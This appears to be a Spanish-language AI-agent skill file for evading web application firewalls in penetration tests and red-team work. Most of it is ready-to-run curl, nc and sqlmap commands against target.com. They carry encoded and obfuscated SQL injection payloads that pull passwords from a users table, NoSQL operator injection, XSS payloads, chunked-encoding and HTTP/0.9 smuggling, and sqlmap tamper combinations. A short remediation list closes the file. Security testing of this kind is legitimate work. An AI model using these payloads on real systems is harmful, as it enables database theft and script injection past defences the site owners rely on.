---
name: evasion-de-firewall-de-aplicaciones-web-waf
description: Evade protecciones de Web Application Firewall (WAF) utilizando trucos de codificación,
  manipulación de métodos HTTP, contaminación de parámetros (parameter pollution) y ofuscación
  de payloads para pasar inyecciones SQL, XSS y otras cargas de explotación más allá de las reglas
  de detección del WAF. Úsese cuando una vulnerabilidad confirmada esté bloqueada por un WAF,
  durante pruebas de penetración o ejercicios de Red Team que requieran evadir controles de
  seguridad perimetral, o al evaluar la efectividad y resistencia a la evasión de reglas WAF.
domain: cybersecurity
subdomain: web-application-security
tags:
- evasion-waf
- bypass-waf
- inyeccion-sql
- xss
- ofuscacion-payloads
- bypass-codificacion
- seguridad-web
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1027
---

# Realización de evasión de firewall de aplicaciones web (WAF)

## Cuándo usar
- Cuando vulnerabilidades confirmadas estén bloqueadas por la detección basada en firmas de un WAF
- Durante pruebas de penetración donde el WAF impida la explotación de problemas conocidos
- Al evaluar la efectividad de las reglas de un WAF frente a técnicas de evasión
- Durante ejercicios de Red Team que requieran evadir controles de seguridad perimetral
- Al probar reglas personalizadas de WAF en cuanto a su integridad y resistencia a evasiones

## Requisitos previos
- Burp Suite Professional con integración de SQLMap
- `wafw00f` para fingerprinting e identificación de WAF
- SQLMap con scripts tamper para evasión automatizada de WAF
- Comprensión de los mecanismos de detección de WAF (firmas, regex, conductual)
- Colección de técnicas de codificación y ofuscación por tipo de ataque
- Conocimiento de los matices del protocolo HTTP explotables para evasión

## Flujo de trabajo

### Paso 1 — Identificar y obtener la huella digital del WAF
```bash
# Detect WAF using wafw00f
wafw00f http://target.com

# Manual WAF detection via response headers
curl -sI http://target.com | grep -iE "x-cdn|server|x-powered-by|x-sucuri|cf-ray|x-akamai"

# Trigger WAF with known bad payload and analyze response
curl "http://target.com/page?id=1' OR 1=1--" -v
# Look for: 403 Forbidden, custom block page, CAPTCHA challenge

# Common WAF indicators:
# Cloudflare: cf-ray header, __cfduid cookie
# AWS WAF: x-amzn-requestid
# ModSecurity: Mod_Security or OWASP CRS error messages
# Akamai: AkamaiGHost header
# Imperva: incap_ses cookie, visid_incap cookie
```

### Paso 2 — Evadir mediante codificación y ofuscación
```bash
# URL encoding bypass
curl "http://target.com/page?id=1%27%20OR%201%3D1--"

# Double URL encoding
curl "http://target.com/page?id=1%2527%2520OR%25201%253D1--"

# Unicode encoding
curl "http://target.com/page?id=1%u0027%u0020OR%u00201%u003D1--"

# HTML entity encoding in body
curl -X POST http://target.com/search \
  -d "q=<script>alert&#40;1&#41;</script>"

# Mixed case SQL keywords
curl "http://target.com/page?id=1' UnIoN SeLeCt password FrOm users--"

# Inline comments between SQL keywords
curl "http://target.com/page?id=1'/*!UNION*//*!SELECT*/password/*!FROM*/users--"

# MySQL version-specific comments
curl "http://target.com/page?id=1' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--"

# Null bytes
curl "http://target.com/page?id=1'%00 OR 1=1--"

# Tab and newline substitution for spaces
curl "http://target.com/page?id=1'%09UNION%0ASELECT%0D1,2,3--"
```

### Paso 3 — Evadir con métodos HTTP y trucos de protocolo
```bash
# Change HTTP method (WAFs may only inspect GET/POST)
curl -X PUT "http://target.com/page?id=1' OR 1=1--"
curl -X PATCH "http://target.com/page" -d "id=1' OR 1=1--"

# Use HTTP/0.9 (no headers)
printf "GET /page?id=1' OR 1=1-- \r\n" | nc target.com 80

# Content-Type manipulation
curl -X POST http://target.com/page \
  -H "Content-Type: application/x-www-form-urlencoded; charset=ibm037" \
  -d "id=1' OR 1=1--"

# Multipart form data (may bypass body inspection)
curl -X POST http://target.com/page \
  -F "id=1' OR 1=1--"

# Chunked Transfer-Encoding
printf "POST /page HTTP/1.1\r\nHost: target.com\r\nTransfer-Encoding: chunked\r\n\r\n4\r\nid=1\r\n11\r\n' OR 1=1--\r\n0\r\n\r\n" | nc target.com 80

# Parameter in unusual locations
curl http://target.com/page -H "X-Forwarded-For: 1' OR 1=1--"
curl http://target.com/page -H "Referer: http://target.com/page?id=1' OR 1=1--"
```

### Paso 4 — Evadir mediante división de payload y HPP
```bash
# HTTP Parameter Pollution
curl "http://target.com/page?id=1' UNION&id=SELECT password FROM users--"

# Split payload across parameters
curl "http://target.com/page?id=1'/*&q=*/UNION SELECT 1,2,3--"

# JSON-based SQLi (many WAFs miss JSON payloads)
curl -X POST http://target.com/api/query \
  -H "Content-Type: application/json" \
  -d '{"id": "1 AND 1=1 UNION SELECT password FROM users"}'

# JSON SQL injection with operators
curl -X POST http://target.com/api/search \
  -H "Content-Type: application/json" \
  -d '{"query": {"$gt":"", "$where":"1==1"}}'

# XML-wrapped payloads
curl -X POST http://target.com/api/data \
  -H "Content-Type: application/xml" \
  -d "<data><id>1' UNION SELECT password FROM users--</id></data>"
```

### Paso 5 — Utilizar scripts tamper de SQLMap
```bash
# SQLMap with built-in tamper scripts
sqlmap -u "http://target.com/page?id=1" --tamper=between,randomcase,space2comment

# Common tamper scripts for WAF bypass:
sqlmap -u "http://target.com/page?id=1" --tamper=charunicodeencode
sqlmap -u "http://target.com/page?id=1" --tamper=space2mssqlhash
sqlmap -u "http://target.com/page?id=1" --tamper=percentage
sqlmap -u "http://target.com/page?id=1" --tamper=chardoubleencode,between

# Multiple tamper scripts combined
sqlmap -u "http://target.com/page?id=1" \
  --tamper=randomcase,space2comment,between,charunicodeencode \
  --random-agent --level 5 --risk 3

# Custom WAF bypass profile
sqlmap -u "http://target.com/page?id=1" \
  --tamper=space2comment,randomcase \
  --delay=2 --random-agent \
  --technique=B --batch
```

### Paso 6 — Técnicas de evasión de WAF para XSS
```bash
# Case variation
curl "http://target.com/page?q=<ScRiPt>alert(1)</ScRiPt>"

# Event handler alternatives
curl "http://target.com/page?q=<img src=x oNerRor=alert(1)>"
curl "http://target.com/page?q=<svg/onload=alert(1)>"
curl "http://target.com/page?q=<body onpageshow=alert(1)>"
curl "http://target.com/page?q=<marquee onstart=alert(1)>"

# JavaScript URI scheme
curl "http://target.com/page?q=<a href=javascript:alert(1)>click</a>"

# Template literal syntax
curl "http://target.com/page?q=<script>alert\x601\x60</script>"

# Concatenation-based bypass
curl "http://target.com/page?q=<script>al\u0065rt(1)</script>"

# HTML encoding within attributes
curl "http://target.com/page?q=<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>"

# Double encoding
curl "http://target.com/page?q=%253Cscript%253Ealert(1)%253C%252Fscript%253E"
```

## Conceptos clave

| Concepto | Descripción |
|----------|-------------|
| Evasión de firmas | Ofuscar payloads para evitar coincidir con patrones regex del WAF |
| Evasión por codificación | Usar codificación URL, Unicode o HTML para disfrazar caracteres maliciosos |
| Evasión a nivel de protocolo | Explotar características del protocolo HTTP (codificación chunked, anulación de método) |
| Scripts tamper | Módulos de SQLMap que transforman payloads para evadir reglas específicas de WAF |
| Confusión de Content-Type | Enviar payloads en tipos de contenido inesperados que el WAF no inspecciona |
| Contaminación de parámetros | Dividir payloads entre parámetros duplicados para evadir la inspección por parámetro |
| Conductual frente a firmas | Modos de detección de WAF: coincidencia de patrones (evadible) frente a detección de anomalías (más difícil) |

## Herramientas y sistemas

| Herramienta | Propósito |
|-------------|-----------|
| wafw00f | Fingerprinting e identificación de WAF |
| SQLMap | Inyección SQL automatizada con scripts tamper para evasión de WAF |
| waf-bypass.com | Base de datos de payloads de evasión de WAF mantenida por la comunidad |
| Awesome-WAF | Repositorio curado de GitHub con técnicas de evasión de WAF |
| Burp Suite | Proxy HTTP para elaboración manual de payloads y análisis de respuestas de WAF |
| XSStrike | Escáner XSS con capacidades de detección y evasión de WAF |

## Escenarios comunes

1. **SQLi a través de JSON** — Evadir el WAF enviando payloads de inyección SQL dentro de cuerpos de solicitud JSON que no son inspeccionados por las reglas del WAF
2. **XSS vía manejadores de eventos** — Usar manejadores de eventos HTML alternativos (`onpageshow`, `onanimationstart`) no cubiertos por las firmas del WAF
3. **Evasión por cadena de codificación** — Aplicar múltiples capas de codificación (URL + Unicode + entidad HTML) para evadir cada capa de decodificación del WAF
4. **Evasión por transferencia fragmentada (chunked)** — Dividir el payload malicioso en segmentos de codificación de transferencia fragmentada HTTP para evitar la coincidencia de patrones
5. **Anulación de método** — Enviar payloads de ataque mediante métodos PUT/PATCH o encabezados personalizados que el WAF no inspecciona

## Formato de salida

```
## WAF Bypass Assessment Report
- **Target**: http://target.com
- **WAF Identified**: Cloudflare (via cf-ray header)
- **Bypass Achieved**: Yes

### WAF Detection Results
| Payload Type | Blocked | Bypass Found |
|-------------|---------|-------------|
| Basic SQLi | Yes | Yes (JSON encoding) |
| UNION SELECT | Yes | Yes (inline comments) |
| XSS <script> | Yes | Yes (SVG onload) |
| Path Traversal | No | N/A (not blocked) |

### Successful Bypass Payloads
| # | Original (Blocked) | Bypass Payload | Technique |
|---|-------------------|---------------|-----------|
| 1 | 1' OR 1=1-- | {"id":"1' OR 1=1--"} | JSON content-type |
| 2 | UNION SELECT | /*!50000UNION*/ /*!50000SELECT*/ | MySQL version comments |
| 3 | <script>alert(1)</script> | <svg/onload=alert(1)> | Alternative tag+event |

### Remediation
- Enable JSON body inspection in WAF rules
- Implement behavioral analysis alongside signature detection
- Add rules for uncommon HTML tags and event handlers
- Enable deep content inspection for all HTTP methods
- Implement request normalization before rule evaluation
```
